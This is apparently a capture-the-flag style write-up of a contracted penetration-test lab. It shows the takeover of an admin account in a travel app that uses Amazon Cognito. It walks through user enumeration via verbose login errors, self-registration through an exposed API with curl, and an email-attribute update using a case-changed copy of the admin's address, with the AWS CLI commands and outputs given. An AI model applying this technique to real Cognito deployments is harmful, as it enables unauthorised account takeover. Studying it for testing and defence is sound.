# Objective 
Incognito Travel is rolling out a new authentication process for their flagship travel application. Before deploying to production, they have contracted Hack Smarter to rigorously test the new authentication flow. The target application leverages Amazon Cognito to handle its identity and access management.

Can you take over the admin's account?

The client has provided you with the URL but no other information for initial access.

# HTTP (80)
I have been given a URL and no other info on this!

![1286](Pasted%20image%2020261211174732.png)

There is limited functionality on the site

Scrolling down i see a user `cory@hacksmarter.hsm`

There is also a login functionality

![](Pasted%20image%2020261211174821.png)

Verbose error message shows me the user account is valid

There is also some interesting source code

# User registration

![](Pasted%20image%2020261211175202.png)

In the source code it gives me the API URL

And then later on in the source code

![](Pasted%20image%2020261211175238.png)

It allows me to register users at `/register`

```python
❯❯❯ curl -X POST 'https://imwcyorqsh.execute-api.us-east-1.amazonaws.com/register' -H 'Content-Type: application/json' --data '{"email":"ethan@hacksmarter.hsm","password":"Password123!"}'

{"message":"Registration Successful."}
```

Using this ill just forge a request and register a user!

![1198](Pasted%20image%2020261211175413.png)

I now have access to the panel!

# Cognito enumeration

![](Pasted%20image%2020261211180544.png)

Going back to the source code, i can see a variable called `COGNITO_CONFIG`

Amazon Cognito is an AWS identity platform for web and mobile apps that handles user sign-up, sign-in, and access control. ⁠

It has two core components that can work independently or together:

User Pools — A tenant-based user directory that authenticates users (via password, passkeys, social login, or SAML/OIDC) and issues JWT tokens. ⁠ Supports MFA and up to 50 custom attributes per user. ⁠

Identity Pools — Exchanges a trusted token for temporary, limited-privilege AWS credentials so your app can call services like Amazon S3 or DynamoDB on the user's behalf. ⁠ Also supports unauthenticated guest users

https://hackingthe.cloud/aws/exploitation/cognito_identity_pool_excessive_privileges/

https://www.cobalt.io/blog/full-account-takeover-via-aws-cognito-misconfiguration

# Account takeover of `cory` using email update

Ill follow the steps of a previously mentioned article from cobalt

```python
❯❯❯ export TOKEN=<TOKEN>
```

First ill export the token

```python
❯❯❯ aws cognito-idp get-user --region us-east-1 --access-token $TOKEN
{
    "Username": "a4f814d8-d0a1-70da-e758-c74857f994cd",
    "UserAttributes": [
        {
            "Name": "email",
            "Value": "ethan@hacksmarter.hsm"
        },
        {
            "Name": "sub",
            "Value": "a4f814d8-d0a1-70da-e758-c74857f994cd"
        }
    ]
}
```

Ill then use this token to check the current users attributes

In this case its only `name` and `value`

```python
❯❯❯ aws cognito-idp update-user-attributes --region us-east-1 --access-token $TOKEN --user-attributes Name=email,Value=Cory@hacksmarter.hsm
{
    "CodeDeliveryDetailsList": [
        {
            "Destination": "C***@h***",
            "DeliveryMedium": "EMAIL",
            "AttributeName": "email"
        }
    ]
}
```

Then following the articles steps ill update the email to the target `cory` with a uppercase character

```python
❯❯❯ aws cognito-idp get-user --region us-east-1 --access-token $TOKEN
{
    "Username": "a4f814d8-d0a1-70da-e758-c74857f994cd",
    "UserAttributes": [
        {
            "Name": "email",
            "Value": "Cory@hacksmarter.hsm"
        },
        {
            "Name": "sub",
            "Value": "a4f814d8-d0a1-70da-e758-c74857f994cd"
        }
    ]
}
```

Then running the same command to verify the change i can see the change in the email

Now i should be able to login as `Cory.hacksmarter.hsm:Password123!`

![905](Pasted%20image%2020261211185347.png)

I have now compromised the admin account

